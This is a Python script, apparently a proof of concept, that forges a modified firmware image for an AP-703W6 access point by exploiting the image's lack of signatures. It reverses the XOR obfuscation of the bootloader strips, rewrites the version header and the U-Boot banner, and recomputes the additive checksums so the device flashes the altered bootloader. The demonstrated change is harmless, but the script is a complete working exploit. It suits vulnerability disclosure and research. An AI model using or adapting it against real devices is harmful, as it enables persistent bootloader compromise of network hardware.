"""Build an attacker-modified ".VUP" firmware image from the vendor AP-703W6 Em 2.2.0 image.

The vendor container carries no signature and no key: every strip has only a 16-bit additive
checksum (sum of its XOR-obfuscated data bytes).  This script therefore simply
  1. changes the 5-byte version string in the header at 0x16 ("2.2.0" -> "9.9.9"; sxfirmparse -c info
     and the web UI print this field, nothing compares it),
  2. replaces the U-Boot banner string inside the bootloader extent (flash 0x002a0000, the
     partition "0:APPSBL" that /etc/init.d/firmware writes on the next reboot),
  3. recomputes sum16 for every changed strip.
usage: python3 -I forge_vup.py <vendor AP-703W6_Em.bin> <forged.bin>
"""
from pathlib import Path
import struct, sys

src, dst = Path(sys.argv[1]), Path(sys.argv[2])
data = bytearray(src.read_bytes())
assert data[:4] == b'.VUP'
VER_OFF, VER_LEN = 0x16, 5                      # header 0x14 = BE16 length 5, then the version string
assert data[VER_OFF:VER_OFF + VER_LEN] == b'2.2.0', data[0x10:0x20]
data[VER_OFF:VER_OFF + VER_LEN] = b'9.9.9'       # (1) header version, never compared

OLD = b'U-Boot 2016.01-ga9ef088 (May 21 2026 - 06:44:25 +0000)'
NEW = b'U-Boot B09-19 POC: bootloader modified by forge_vup.py'
assert len(NEW) <= len(OLD)
APPSBL_START, APPSBL_LEN = 0x2a0000, 526860
FILLS = bytes.fromhex('c3 f3 bc 8a cc e5 d7 9f')

# index all strips: (file offset of data, seq, flash address, size)
strips = []
p = 0x4f
while True:
    op, seq, address, size = struct.unpack_from('>HHIH', data, p)
    if seq == 0xffff:
        break
    assert op == 3
    strips.append((p + 10, seq, address, size))
    p += 12 + size

# decode the bootloader extent, patch, re-encode strip by strip
bl = [s for s in strips if APPSBL_START <= s[2] < APPSBL_START + APPSBL_LEN]
ext = bytearray()
for off, seq, address, size in bl:
    key = FILLS[(seq - 1) % 8]
    ext.extend(b ^ key for b in data[off:off + size])
assert ext[:4] == b'\x7fELF' and len(ext) == APPSBL_LEN
i = ext.find(OLD)
assert i >= 0 and ext.find(OLD, i + 1) < 0, 'banner string not found / not unique'
pos = 0
changed = 0
for off, seq, address, size in bl:
    lo, hi = pos, pos + size
    pos = hi
    if lo <= i < hi:                              # strip(s) holding the banner
        new = bytearray(ext[lo:hi])
        a, b = i - lo, min(i + len(OLD), hi) - lo
        new[a:b] = NEW[:b - a]
        enc = bytes(v ^ FILLS[(seq - 1) % 8] for v in new)
        data[off:off + size] = enc
        data[off + size:off + size + 2] = struct.pack('>H', sum(enc) & 0xffff)
        changed += 1
assert changed == 1, changed
dst.write_bytes(data)
print(f'written {dst} ({len(data)} bytes); strips re-checksummed: {changed}; '
      f'header version {bytes(data[VER_OFF:VER_OFF+VER_LEN])!r}')
